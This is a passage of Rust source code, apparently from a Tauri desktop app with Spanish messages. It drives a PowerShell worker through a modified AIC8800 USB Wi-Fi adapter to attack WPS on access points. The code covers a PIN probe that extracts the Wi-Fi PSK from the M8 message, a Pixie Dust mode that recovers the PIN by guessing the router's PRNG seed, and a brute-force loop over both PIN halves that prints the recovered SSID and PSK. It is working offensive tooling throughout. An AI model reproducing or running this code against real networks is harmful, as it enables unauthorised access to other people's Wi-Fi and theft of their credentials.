      .or_else(|| std::env::var("CARGO_MANIFEST_DIR").ok().and_then(|m|
            std::path::Path::new(&m).parent().map(|w| w.join("driver_re").join("usb_tx").join("aic_deauth.ps1")))
          .filter(|p| p.exists()))
      .map(|p| p.to_string_lossy().into_owned())
      .unwrap_or_else(|| root.join("aic_deauth.ps1").to_string_lossy().into_owned());
    if !std::path::Path::new(&script).exists() {
        return fail(format!("❌ aic_deauth.ps1 no encontrado (buscado en {})", root.display()));
    }
    let usb_inf = {
        let cands = [
            root.join("aic_winusb_pkg").join("aic8800_winusb.inf"),
            root.join("aic8800_winusb.inf"),
        ];
        cands.iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default()
    };
    let ssid_hex: String = ssid.as_bytes().iter().map(|b| format!("{b:02X}")).collect();
    let log = "C:\\Users\\Public\\aic_deauth_app.log";
    let result_file = "C:\\Users\\Public\\aic_deauth_app.result";

    let response_timeout_ms = crate::app_config::num("wps.responseTimeoutMs", 6000).clamp(500, 120_000);
    // 1.0.148: reintentos M2D de la sonda manual (sesión WPS nueva).
    let m2d_retries = crate::app_config::num("wps.m2dRetries", 2).clamp(0, 5) as u32;
    let m2d_retry_delay_ms = crate::app_config::num("wps.m2dRetryDelayMs", 1000).clamp(0, 10_000);
    let q = |s: &str| s.replace('\'', "''");
    let inner = format!(
        "$env:AIC_WPS_RESPONSE_TIMEOUT_MS = {}; $env:AIC_WPS_M2D_RETRIES = {}; $env:AIC_WPS_M2D_RETRY_DELAY_MS = {}; & '{}' -Mode wpsprobe -Bssid '{}' -Freq {} -SsidHex '{}' -Pin '{}' \
         -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        response_timeout_ms,
        m2d_retries,
        m2d_retry_delay_ms,
        q(&script), q(&bssid), freq, q(&ssid_hex), q(&pin_digits),
        q(&exe), q(&usb_inf), q(log), q(result_file),
    );

    let _guard = aic_lock().lock().await;
    let _ = std::fs::remove_file(result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));
    let spawn = tauri::async_runtime::spawn_blocking(move || {
        crate::process_util::hidden_command("powershell.exe")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &inner])
            .output()
    }).await;
    let _output = match spawn {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => return fail(format!("❌ No se pudo lanzar elevación (UAC): {e}")),
        Err(_) => return fail("join error".into()),
    };
    let result_code = read_result_text(result_file)
        .and_then(|s| s.strip_prefix("result=").map(|v| v.to_string()))
        .and_then(|v| v.parse::<i32>().ok());
    let output = std::fs::read_to_string(format!("{result_file}.out")).unwrap_or_default();
    let log_text = std::fs::read_to_string(log).unwrap_or_default();
    let combined = if output.is_empty() { log_text.clone() } else { format!("{output}\n--- log ---\n{log_text}") };
    if let Some(hint) = wps_binding_hint(&log_text) {
        let mut r = fail(hint);
        r.output = combined.clone();
        return r;
    }
    let mut restored_vendor = log_text.contains("Vendor restored:");
    let result_code = match result_code {
        Some(c) => c,
        None => return fail(format!("❌ El script elevado no produjo resultado (¿UAC cancelado?). Log: {log}")),
    };
    if !restored_vendor && result_code == 2 && retry_vendor_restore_once().await {
        restored_vendor = true;
    }
    let Some(sum) = parse_wps_probe_result(&combined) else {
        return fail(format!("❌ Sin línea AIC_WPS_PROBE_RESULT (result={result_code}). Log: {log}\n{combined}"));
    };
    if sum.arg_error {
        return AicWpsProbeResult {
            success: false, pin_first_half_ok: false, associated: sum.associated,
            m2: sum.m2, m3: sum.m3, m4: sum.m4, m5: sum.m5, m6: sum.m6,
            m7: sum.m7, m8: sum.m8, eap_success: sum.eap_success,
            setup_locked: sum.cfg_error == Some(15), cfg_error: sum.cfg_error,
            credential: None, restored_vendor,
            message: "❌ El worker rechazó los argumentos (PIN/SSID)".into(),
            output: combined,
        };
    }
    let credential = parse_wps_credential(&combined);
    let success = credential.as_ref().map(|c| !c.psk.is_empty()).unwrap_or(false);
    let pin_first_half_ok = sum.m4 && sum.cfg_error == Some(0);
    let setup_locked = sum.cfg_error == Some(15);
    let message = if success {
        let c = credential.as_ref().unwrap();
        format!("✅ PSK recuperada (M8): SSID '{}' PSK '{}'.", c.ssid, c.psk)
    } else if !sum.associated {
        format!("⚠️ Asociación 802.11 NO completada: {}. Sin enlace no hay EAPOL ni bucle PIN; no se simula.", assoc_failure_text(sum.assoc_status))
    } else if setup_locked {
        "❌ El AP tiene WPS bloqueado (ConfigError=15 SETUP_LOCKED); no seguir insistiendo sin desbloqueo.".into()
    } else if sum.eap_fail {
        "❌ El AP terminó el EAP con failure (WPS rechazado o intento bloqueado).".into()
    } else if !sum.m2 {
        // Orden: `sin_respuesta_eap` antes que M2D; su explicación parentética
        // menciona «M2D» y antes se confundía con una respuesta M2D real.
        if combined.contains("sin_respuesta_eap") {
            "⚠️ Asociado, pero el AP no respondió al inicio WPS dentro de la ventana de respuesta (sin EAP-Request/Identity/WSC_Start/M2/M2D → no hubo M1→M2). No es fallo del PIN ni del código.".into()
        } else if combined.contains("AIC_WPS_PROBE m2d") {
            let retries = sum.m2d_retries;
            let retry_txt = if retries > 0 {
                format!("Se reintentó {} veces con sesión WPS nueva; sigue M2D.", retries)
            } else {
                "La sonda se detuvo sin reintentar.".to_string()
            };
            format!(
                "⚠️ El AP respondió M2D (registrador WPS sin sesión activa ahora; no concede PIN). El WSC_ACK se envió automáticamente; {} sin M2 no hay M4/M6. No es fallo del PIN ni del código.",
                retry_txt
            )
        } else {
            "⚠️ Asociado, pero el AP no respondió al inicio WPS (sin EAP-Request/Identity → no hubo M1→M2). No es fallo del PIN ni del código.".into()
        }
    } else if !sum.m3 {
        "⚠️ M2 recibido, pero no se pudo completar M3 (cripto/atributos). No se envía PIN a ciegas.".into()
    } else if !sum.m4 {
        "⚠️ M3 enviado, pero el AP no envió M4.".into()
    } else if !pin_first_half_ok {
        format!("❌ PIN rechazado en M4 (cfg_error={:?}).", sum.cfg_error)
    } else if !sum.m5 {
        "⚠️ Primera mitad del PIN aceptada (M4), pero no se pudo/envió M5.".into()
    } else if !sum.m6 {
        "⚠️ M4 ok y M5 enviado, pero el AP no envió M6: segunda mitad sin probar.".into()
    } else if !sum.m7 {
        "⚠️ M6 recibido (segunda mitad ok), pero no se pudo/envió M7.".into()
    } else if !sum.m8 {
        "⚠️ M7 enviado, pero el AP no envió M8: sin credencial no hay PSK.".into()
    } else if sum.m8 && !sum.cred {
        "⚠️ M8 recibido, pero la credencial no se pudo descifrar/parsear: no hay PSK.".into()
    } else {
        "⚠️ Flujo M1–M8 sin credencial parseada: no se da por éxito.".into()
    };
    AicWpsProbeResult {
        success,
        pin_first_half_ok,
        associated: sum.associated,
        m2: sum.m2, m3: sum.m3, m4: sum.m4, m5: sum.m5, m6: sum.m6,
        m7: sum.m7, m8: sum.m8, eap_success: sum.eap_success,
        setup_locked, cfg_error: sum.cfg_error,
        credential,
        restored_vendor,
        message,
        output: combined,
    }
}

/// E0-46 F6: AIC registrador (Pixie live). Con PIN de 8 dígitos se usan R-Hash1/2
/// conocidos; con PIN vacío/`pixie` se busca la semilla del PRNG del AP tras M3
/// (`pixie_recover_pin_from_seeds`) y se recupera el PIN real. Éxito SOLO con
/// pixie_pin real (no simulado). M2D/sin M3-M7 o sin pixie se reporta honesto.
#[command]
pub async fn aic_wps_registrar_probe(
    bssid: String,
    freq: u16,
    ssid: String,
    pin: String,
) -> AicWpsProbeResult {
    let fail = |msg: String| AicWpsProbeResult {
        success: false, pin_first_half_ok: false, associated: false,
        m2: false, m3: false, m4: false, m5: false, m6: false,
        m7: false, m8: false, eap_success: false, setup_locked: false,
        cfg_error: None, credential: None,
        restored_vendor: false, message: msg, output: String::new(),
    };
    let bssid = bssid.trim().to_lowercase();
    if !is_mac(&bssid) { return fail("❌ BSSID inválido".into()); }
    if !(2412..=5865).contains(&freq) { return fail("❌ Frecuencia fuera de 2,4/5 GHz (2412–5865 MHz)".into()); }
    let ssid = ssid.trim().to_string();
    if ssid.is_empty() || ssid.len() > 32 { return fail("❌ SSID vacío o > 32 bytes".into()); }
    let pin_trim = pin.trim().to_string();
    let pixie_mode = pin_trim.is_empty() || pin_trim.eq_ignore_ascii_case("pixie");
    let pin_arg = if pixie_mode {
        "pixie".to_string()
    } else {
        let pin_digits: String = pin_trim.chars().filter(|c| c.is_ascii_digit()).collect();
        if pin_digits.len() != 8 {
            return fail("El modo registrador necesita un PIN de 8 digitos, o vacío/«pixie» para recuperarlo por semilla PRNG".into());
        }
        pin_digits
    };
    let root = match usb_tx_root() {
        Some(d) => d,
        None => return fail("❌ Binarios usb_tx no encontrados (aic_fw.exe). Compila driver_re/usb_tx.".into()),
    };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = [
        root.join("aic_deauth.ps1"),
        root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1"),
    ].into_iter().find(|p| p.exists())
      .or_else(|| std::env::var("CARGO_MANIFEST_DIR").ok().and_then(|m|
            std::path::Path::new(&m).parent().map(|w| w.join("driver_re").join("usb_tx").join("aic_deauth.ps1")))
          .filter(|p| p.exists()))
      .map(|p| p.to_string_lossy().into_owned())
      .unwrap_or_else(|| root.join("aic_deauth.ps1").to_string_lossy().into_owned());
    if !std::path::Path::new(&script).exists() {
        return fail(format!("❌ aic_deauth.ps1 no encontrado (buscado en {})", root.display()));
    }
    let usb_inf = {
        let cands = [
            root.join("aic_winusb_pkg").join("aic8800_winusb.inf"),
            root.join("aic8800_winusb.inf"),
        ];
        cands.iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default()
    };
    let ssid_hex: String = ssid.as_bytes().iter().map(|b| format!("{b:02X}")).collect();
    let log = "C:\\Users\\Public\\aic_deauth_app.log";
    let result_file = "C:\\Users\\Public\\aic_deauth_app.result";

    let q = |s: &str| s.replace('\'', "''");
    // Detener comparte el fichero de cancelación del bucle WPS: la fase Pixie
    // también se puede abortar desde la UI mientras corre la búsqueda.
    let (progress_file, cancel_file) = wps_temp_paths();
    let progress_s = progress_file.to_string_lossy().into_owned();
    let cancel_s = cancel_file.to_string_lossy().into_owned();
    // Pixie por semilla: ventana de semillas alrededor de ahora (el AP siembra
    // su PRNG al arrancar). Límites en config/uifipill.json (`wps.pixie*`).
    let pixie_seeds = crate::app_config::num("wps.pixieSeedCount", 3600).min(200_000);
    let pixie_window = crate::app_config::num("wps.pixieSeedWindowSecs", 3600).min(86_400);
    let pixie_model = crate::app_config::text("wps.pixiePrng", "sha256");
    let seed_start = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
        .saturating_sub(pixie_window);
    let inner = format!(
        "$env:AIC_WPS_PIXIE_SEEDS = {}; $env:AIC_WPS_PIXIE_MODEL = '{}'; $env:AIC_WPS_PIXIE_SEED_START = {}; \
         & '{}' -Mode wpsreg -Bssid '{}' -Freq {} -SsidHex '{}' -Pin '{}' \
         -ProgressPath '{}' -CancelPath '{}' \
         -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        pixie_seeds, q(&pixie_model), seed_start,
        q(&script), q(&bssid), freq, q(&ssid_hex), q(&pin_arg),
        q(&progress_s), q(&cancel_s),
        q(&exe), q(&usb_inf), q(log), q(result_file),
    );

    let _guard = aic_lock().lock().await;
    let _ = std::fs::remove_file(&cancel_file);
    let _ = std::fs::remove_file(&progress_file);
    let _ = std::fs::remove_file(result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));
    let spawn = tauri::async_runtime::spawn_blocking(move || {
        crate::process_util::hidden_command("powershell.exe")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &inner])
            .output()
    }).await;
    let _output = match spawn {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => return fail(format!("❌ No se pudo lanzar elevación (UAC): {e}")),
        Err(_) => return fail("join error".into()),
    };
    let result_code = read_result_text(result_file)
        .and_then(|s| s.strip_prefix("result=").map(|v| v.to_string()))
        .and_then(|v| v.parse::<i32>().ok());
    let output = std::fs::read_to_string(format!("{result_file}.out")).unwrap_or_default();
    let log_text = std::fs::read_to_string(log).unwrap_or_default();
    let combined = if output.is_empty() { log_text.clone() } else { format!("{output}\n--- log ---\n{log_text}") };
    let mut restored_vendor = log_text.contains("Vendor restored:");
    let result_code = match result_code {
        Some(c) => c,
        None => return fail(format!("❌ El script elevado no produjo resultado (¿UAC cancelado?). Log: {log}")),
    };
    if !restored_vendor && result_code == 2 && retry_vendor_restore_once().await {
        restored_vendor = true;
    }
    let Some(sum) = parse_wps_reg_result(&combined) else {
        return fail(format!("❌ Sin línea AIC_WPS_REG_RESULT (result={result_code}). Log: {log}\n{combined}"));
    };
    if sum.arg_error {
        return AicWpsProbeResult {
            success: false, pin_first_half_ok: false, associated: false,
            m2: sum.m2, m3: sum.m3, m4: sum.m4, m5: sum.m5, m6: sum.m6,
            m7: sum.m7, m8: false, eap_success: false, setup_locked: false,
            cfg_error: None, credential: None, restored_vendor,
            message: "❌ El worker rechazó los argumentos (PIN/SSID)".into(),
            output: combined,
        };
    }
    let success = sum.pixie_pin != "none";
    let reason = sum.inconclusive.clone().unwrap_or_else(|| sum.pixie_none.clone());
    let seed_hit = combined.contains("pixie_seed=");
    let message = if success {
        if seed_hit {
            format!("✅ Pixie por semilla PRNG: PIN {} (recuperado en el intercambio)", sum.pixie_pin)
        } else {
            format!("✅ Pixie live: PIN {}", sum.pixie_pin)
        }
    } else if sum.cancelled {
        "⚠️ Pixie live cancelado por el usuario.".to_string()
    } else if sum.m1 && !sum.m2 {
        "⚠️ Pixie live: M1 recibido, pero no se construyó M2 (ver inconcluso).".to_string()
    } else if !sum.m1 {
        format!("⚠️ Pixie live: sin M1/M3-M7 del objetivo; el modo registrador espera un enrollee WPS ({})",
            if reason.is_empty() { "sin M7/M3-M7".to_string() } else { reason })
    } else {
        format!("⚠️ Pixie live: sin PIN/PSK ({})", if reason.is_empty() { "sin M7/M3-M7".to_string() } else { reason })
    };
    AicWpsProbeResult {
        success,
        pin_first_half_ok: false,
        associated: sum.assoc == Some(0),
        m2: sum.m2, m3: sum.m3, m4: sum.m4, m5: sum.m5, m6: sum.m6,
        m7: sum.m7, m8: false, eap_success: false, setup_locked: false,
        cfg_error: None, credential: None, restored_vendor,
        message, output: combined,
    }
}

// ── E0-46 F4: bucle de PIN WPS nativo (mitades, progreso y cancelación) ──────

#[derive(Serialize, Clone, Debug, PartialEq, Eq)]
pub struct AicWpsLoopResult {
    /// Solo `true` con PSK real parseada del Credential de M8.
    pub success: bool,
    pub cancelled: bool,
    /// credential | cancelled | locked | max_attempts | exhausted | unassociated | pin_confirmed | aborted | error
    pub status: String,
    pub attempts: u64,
    pub max_attempts: u64,
    pub associated: bool,
    pub setup_locked: bool,
    pub cfg_error: Option<u16>,
    pub credential: Option<AicWpsCredential>,
    /// PIN confirmado (M4+M6) aunque no haya PSK/M8; `None` si no se confirmó.
    pub pin: Option<String>,
    pub restored_vendor: bool,
    pub message: String,
    pub output: String,
}

#[derive(Debug, Default, PartialEq, Eq)]
pub(crate) struct WpsProgressLine {
    pub attempt: u64,
    pub max: u64,
    pub pin: String,
    pub outcome: String,
    pub m4: bool,
    pub m6: bool,
    /// 0 = primer intento del PIN; >0 = reintento del mismo PIN tras inconcluso.
    pub retry: u64,
}

/// Interpreta UNA línea del fichero de progreso del worker (`attempt=… max=…
/// pin=******** outcome=… m4=… m6=…`). El PIN va SIEMPRE enmascarado por el
/// worker; este parser no acepta dígitos crudos como PIN.
pub(crate) fn parse_wps_progress_line(line: &str) -> Option<WpsProgressLine> {
    let line = line.trim();
    if line.is_empty() || !line.contains("attempt=") {
        return None;
    }
    let toks: Vec<&str> = line.split_whitespace().collect();
    let get = |k: &str| toks.iter().find_map(|t| t.strip_prefix(k));
    let attempt = get("attempt=").and_then(|v| v.parse::<u64>().ok())?;
    let max = get("max=").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
    let pin = get("pin=").unwrap_or("********").to_string();
    if pin.chars().any(|c| c.is_ascii_digit()) {
        return None;
    }
    let outcome = get("outcome=").unwrap_or("inconcluso").to_string();
    let retry = get("retry=").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
    let flag = |k: &str| get(k).map(|v| v == "true").unwrap_or(false);
    Some(WpsProgressLine {
        attempt,
        max,
        pin,
        outcome,
        m4: flag("m4="),
        m6: flag("m6="),
        retry,
    })
}

pub(crate) fn wps_progress_message(p: &WpsProgressLine) -> String {
    let inconclusive = if p.retry > 0 {
        format!("inconcluso (timeout/transporte tras respuesta del AP): reintento {} del mismo PIN; no se marca como incorrecto", p.retry)
    } else {
        "inconcluso (M2D, sin respuesta EAP o timeout): no se marca el PIN como incorrecto; el bucle decide si reintenta o se detiene".to_string()
    };
    let base = match p.outcome.as_str() {
        "primera_mitad_rechazada" => "primera mitad rechazada en M4; pasa a la siguiente P1",
        "segunda_mitad_rechazada" => "primera mitad M4 aceptada; segunda rechazada en M6; siguiente P2 de la misma P1",
        "credencial" => "M8 con credencial recibida; validando PSK real",
        "bloqueado" => "el AP bloqueó WPS (ConfigError=15/login); bucle detenido",
        "cancelado" => "cancelado por el usuario; sin PSK",
        _ => inconclusive.as_str(),
    };
    if p.max > 0 {
        format!("WPS PIN intento {}/{} (PIN {}): {}.", p.attempt, p.max, p.pin, base)
    } else {
        format!("WPS PIN intento {} (PIN {}): {}.", p.attempt, p.pin, base)
    }
}

pub(crate) fn wps_temp_paths() -> (std::path::PathBuf, std::path::PathBuf) {
    let tmp = std::env::temp_dir();
    let pid = std::process::id();
    (
        tmp.join(format!("uifipill_wps_progress_{pid}.log")),
        tmp.join(format!("uifipill_wps_cancel_{pid}.flag")),
    )
}

fn emit_wps_progress(app: &tauri::AppHandle, progress: &std::path::Path, seen: &mut usize) {
    let Ok(text) = std::fs::read_to_string(progress) else { return };
    let mut lines: Vec<&str> = text.lines().collect();
    if !text.ends_with('\n') && !lines.is_empty() {
        lines.pop(); // línea a medio escribir: se procesará en el siguiente sondeo
    }
    if lines.len() <= *seen {
        return;
    }
    for line in lines.iter().skip(*seen) {
        if let Some(p) = parse_wps_progress_line(line) {
            let msg = wps_progress_message(&p);
            let _ = app.emit("wps-progress", serde_json::json!({
                "phase": "attempt",
                "attempt": p.attempt,
                "max": p.max,
                "pin": p.pin,
                "outcome": p.outcome,
                "m4": p.m4,
                "m6": p.m6,
                "message": msg,
            }));
        }
    }
    *seen = lines.len();
}

fn wps_stop_reason(out: &str) -> Option<String> {
    let line = out.lines().find(|l| l.contains("AIC_WPS_LOOP_STOP"))?;
    line.split_once("reason=").map(|(_, v)| v.trim().to_string())
}

/// E0-46 F4: recorre el espacio PIN por mitades (P1/P2) reutilizando el enlace
/// asociado; cada intento es M1–M8 real. Éxito SOLO con PSK real de M8; parada
/// ante ConfigError=15 (lockout), cancelación, tope o fallo de transporte (sin
/// marcar el PIN como incorrecto). Límites en `config/uifipill.json` (`wps`).
#[command]
pub async fn aic_wps_pin_loop(
    app: tauri::AppHandle,
    bssid: String,
    freq: u16,
    ssid: String,
    start_p1: Option<u16>,
    start_p2: Option<u16>,
) -> AicWpsLoopResult {
    let max_attempts_cfg = crate::app_config::num("wps.maxAttempts", 100).clamp(1, 1_000_000);
    let fail = |msg: String| AicWpsLoopResult {
        success: false,
        cancelled: false,
        status: "error".into(),
        attempts: 0,
        max_attempts: max_attempts_cfg,
        associated: false,
        setup_locked: false,
        cfg_error: None,
        credential: None,
        restored_vendor: false,
        pin: None,
        message: msg,
        output: String::new(),
    };
    let bssid = bssid.trim().to_lowercase();
    if !is_mac(&bssid) { return fail("❌ BSSID inválido".into()); }
    if !(2412..=5865).contains(&freq) {
        return fail("❌ Frecuencia fuera de 2,4/5 GHz (2412–5865 MHz)".into());
    }
    let ssid = ssid.trim().to_string();
    if ssid.is_empty() || ssid.len() > 32 {
        return fail("❌ SSID vacío o > 32 bytes".into());
    }
    let p1 = start_p1.unwrap_or(0);
    let p2 = start_p2.unwrap_or(0);
    if p1 > 9999 || p2 > 999 {
        return fail("❌ Rango de reanudación inválido: P1 0000–9999 y P2 000–999".into());
    }
    let pin_delay_ms = crate::app_config::num("wps.pinDelayMs", 200).min(60_000);
    let step_timeout_ms = crate::app_config::num("wps.stepTimeoutMs", 15_000).clamp(1_000, 120_000);
    let response_timeout_ms = crate::app_config::num("wps.responseTimeoutMs", 6000).clamp(500, 120_000);
    let max_attempts = max_attempts_cfg;
    let inconclusive_retries = crate::app_config::num("wps.inconclusiveRetries", 3).clamp(0, 20);

    let root = match usb_tx_root() {
        Some(d) => d,
        None => return fail("❌ Binarios usb_tx no encontrados (aic_fw.exe). Compila driver_re/usb_tx.".into()),
    };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = [
        root.join("aic_deauth.ps1"),
        root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1"),
    ].into_iter().find(|p| p.exists())
      .or_else(|| std::env::var("CARGO_MANIFEST_DIR").ok().and_then(|m|
            std::path::Path::new(&m).parent().map(|w| w.join("driver_re").join("usb_tx").join("aic_deauth.ps1")))
          .filter(|p| p.exists()))
      .map(|p| p.to_string_lossy().into_owned())
      .unwrap_or_else(|| root.join("aic_deauth.ps1").to_string_lossy().into_owned());
    if !std::path::Path::new(&script).exists() {
        return fail(format!("❌ aic_deauth.ps1 no encontrado (buscado en {})", root.display()));
    }
    let usb_inf = {
        let cands = [
            root.join("aic_winusb_pkg").join("aic8800_winusb.inf"),
            root.join("aic8800_winusb.inf"),
        ];
        cands.iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default()
    };
    let ssid_hex: String = ssid.as_bytes().iter().map(|b| format!("{b:02X}")).collect();
    let log = "C:\\Users\\Public\\aic_deauth_app.log";
    let result_file = "C:\\Users\\Public\\aic_deauth_app.result";
    let (progress_file, cancel_file) = wps_temp_paths();
    let progress_s = progress_file.to_string_lossy().into_owned();
    let cancel_s = cancel_file.to_string_lossy().into_owned();

    let q = |s: &str| s.replace('\'', "''");
    let pin_arg = format!("auto:{p1}:{p2}");
    let inner = format!(
        "$env:AIC_WPS_INCONCLUSIVE_RETRIES = {inconclusive_retries}; $env:AIC_WPS_RESPONSE_TIMEOUT_MS = {response_timeout_ms}; & '{}' -Mode wpsprobe -Bssid '{}' -Freq {} -SsidHex '{}' -Pin '{}' \
         -WpsMaxAttempts {} -WpsDelayMs {} -WpsStepTimeoutMs {} \
         -ProgressPath '{}' -CancelPath '{}' \
         -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        q(&script), q(&bssid), freq, q(&ssid_hex), pin_arg,
        max_attempts, pin_delay_ms, step_timeout_ms,
        q(&progress_s), q(&cancel_s),
        q(&exe), q(&usb_inf), q(log), q(result_file),
    );

    let _guard = aic_lock().lock().await;
    let _ = std::fs::remove_file(&cancel_file);
    let _ = std::fs::remove_file(&progress_file);
    let _ = std::fs::remove_file(result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));

    let emit_phase = |phase: &str, message: String, extra: serde_json::Value| {
        let mut payload = serde_json::json!({
            "phase": phase,
            "attempt": 0,
            "max": max_attempts,
            "pin": "********",
            "message": message,
        });
        if let (Some(dst), Some(src)) = (payload.as_object_mut(), extra.as_object()) {
            for (k, v) in src {
                dst.insert(k.clone(), v.clone());
            }
        }
        let _ = app.emit("wps-progress", payload);
    };
    emit_phase("starting", format!("Lanzando bucle WPS PIN por mitades desde P1 {:04}/P2 {:03} (tope {} intentos; acepta UAC).", p1, p2, max_attempts), serde_json::json!({}));

    let mut cmd = crate::process_util::hidden_command("powershell.exe");
    cmd.args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &inner])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null());
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => return fail(format!("❌ No se pudo lanzar elevación (UAC): {e}")),
    };
    let mut seen_lines = 0usize;
    let exit_status = loop {
        emit_wps_progress(&app, &progress_file, &mut seen_lines);
        match child.try_wait() {
            Ok(Some(st)) => break Some(st),
            Ok(None) => {
                tokio::time::sleep(std::time::Duration::from_millis(250)).await;
            }
            Err(_) => break None,
        }
    };
    emit_wps_progress(&app, &progress_file, &mut seen_lines);
    let _ = std::fs::remove_file(&progress_file);
    let _ = std::fs::remove_file(&cancel_file);
    let _ = exit_status;

    let result_code = read_result_text(result_file)
        .and_then(|s| s.strip_prefix("result=").map(|v| v.to_string()))
        .and_then(|v| v.parse::<i32>().ok());
    let output = std::fs::read_to_string(format!("{result_file}.out")).unwrap_or_default();
    let log_text = std::fs::read_to_string(log).unwrap_or_default();
    let combined = if output.is_empty() { log_text.clone() } else { format!("{output}\n--- log ---\n{log_text}") };
    let mut restored_vendor = log_text.contains("Vendor restored:");
    let result_code = match result_code {
        Some(c) => c,
        None => return fail(format!("❌ El script elevado no produjo resultado (¿UAC cancelado?). Log: {log}")),
    };
    if !restored_vendor && result_code == 2 && retry_vendor_restore_once().await {
        restored_vendor = true;
    }
    let Some(sum) = parse_wps_probe_result(&combined) else {
        return fail(format!("❌ Sin línea AIC_WPS_PROBE_RESULT (result={result_code}). Log: {log}\n{combined}"));
    };
    if sum.arg_error {
        let mut r = fail("❌ El worker rechazó los argumentos (rango PIN/SSID)".into());
        r.output = combined;
        r.restored_vendor = restored_vendor;
        return r;
    }
    let credential = parse_wps_credential(&combined);
    let success = credential.as_ref().map(|c| !c.psk.is_empty()).unwrap_or(false);
    let status = if success {
        "credential".to_string()
    } else {
        match sum.loop_kind.as_str() {
            "" | "single" | "credential" => "aborted".to_string(),
            other => other.to_string(),
        }
    };
    let cancelled = status == "cancelled";
    let setup_locked = status == "locked" || sum.cfg_error == Some(15);
    let attempts = sum.attempts;
    let stop_reason = wps_stop_reason(&combined);
    let message = if success {
        let c = credential.as_ref().unwrap();
        format!("✅ PSK recuperada de M8 tras {} intento(s): SSID '{}' PSK '{}' PIN {}.", attempts, c.ssid, c.psk, sum.pin_ok.as_deref().unwrap_or("—"))
    } else if cancelled {
        format!("⏹ Bucle cancelado por el usuario tras {} intento(s). No hay PSK; la antena se restaura (vendor={}).", attempts, restored_vendor)
    } else if setup_locked {
        format!("❌ WPS bloqueado por el AP (ConfigError=15 SETUP_LOCKED) tras {} intento(s): bucle detenido, no se insiste.", attempts)
    } else if status == "pin_confirmed" {
        format!("🔑 PIN correcto: {} (M4+M6 aceptados). M8/PSK no disponible; con este PIN puedes enrollar tu equipo por WPS. El PIN no es la contraseña Wi-Fi.", sum.pin_ok.as_deref().unwrap_or("????????"))
    } else if status == "max_attempts" {
        format!("⚠️ Tope de {} intento(s) alcanzado sin PSK real. No se declara éxito; puedes reanudar desde otro P1/P2.", attempts)
    } else if status == "exhausted" {
        format!("⚠️ Espacio PIN agotado (P1 0000–9999 / P2 000–999) sin PSK real tras {} intento(s).", attempts)
    } else if !sum.associated || status == "unassociated" {
        format!("⚠️ Asociación 802.11 NO completada: {}. Sin enlace no hay EAPOL ni bucle PIN; no se simula.", assoc_failure_text(sum.assoc_status))
    } else if let Some(reason) = stop_reason {
        let reason_low = reason.to_lowercase();
        let m2d_seen = combined.contains("AIC_WPS_PROBE m2d");
        // Orden: `sin_respuesta_eap` antes que M2D (su explicación menciona «M2D»).
        if reason_low.contains("sin_respuesta_eap") || reason_low.contains("sin respuesta eap") {
            format!("⚠️ El AP no respondió al inicio WPS dentro de la ventana de respuesta (sin EAP-Request/Identity/WSC_Start/M2/M2D → no hubo M1→M2) ({}). Asociación 802.11 correcta; no es fallo del PIN ni del código.", reason)
        } else if reason_low.contains("m2d") {
            format!("⚠️ El AP respondió M2D ({}): registrador WPS sin sesión activa ahora; no concede PIN. El WSC_ACK se envió automáticamente y el intento se detuvo sin reintentar; sin M2 no hay M4/M6. No es fallo del PIN ni del código.", reason)
        } else if reason_low.contains("sin m1") || reason_low.contains("identity") {
            let extra = if m2d_seen {
                " El primer intento sí recibió M2D del AP; después dejó de responder al inicio WPS."
            } else {
                ""
            };
            format!("⚠️ El AP no respondió al inicio WPS (sin EAP-Request/Identity, así que no hubo M1→M2) ({}). Asociación 802.11 correcta; no es fallo del PIN ni del código.{}", reason, extra)
        } else if m2d_seen && !reason_low.contains("asociacion") {
            format!("⚠️ El AP respondió M2D durante el intento ({}): registrador WPS sin sesión activa ahora; no concede PIN. El WSC_ACK se envió automáticamente; sin M2 no hay M4/M6. No es fallo del PIN ni del código.", reason)
        } else {
            format!("⚠️ Bucle detenido sin PSK ({}). No se marca el PIN como incorrecto ni se simula éxito.", reason)
        }
    } else if sum.eap_fail {
        "⚠️ EAP failure del AP durante el intento; sin PSK real no hay éxito.".into()
    } else {
        format!("⚠️ Bucle terminado sin credencial M8 parseable (loop={}). No se declara éxito.", if sum.loop_kind.is_empty() { "?" } else { sum.loop_kind.as_str() })
    };
    AicWpsLoopResult {
        success,
        cancelled,
        status,
        attempts,
        max_attempts,
        associated: sum.associated,
        setup_locked,
cfg_error: sum.cfg_error,
        credential,
        pin: sum.pin_ok.clone(),
        restored_vendor,
        message,
        output: combined,
    }
}

/// E0-46 F4: solicita Detener al bucle WPS en curso. El worker comprueba el
/// fichero de cancelación entre lecturas/intentos y sale con estado
/// `cancelled`; el script restaura el vendor en su `finally`. No simula nada.
#[command]
pub fn aic_wps_cancel() -> bool {
    let (_, cancel_file) = wps_temp_paths();
    std::fs::write(&cancel_file, "1").is_ok()
}
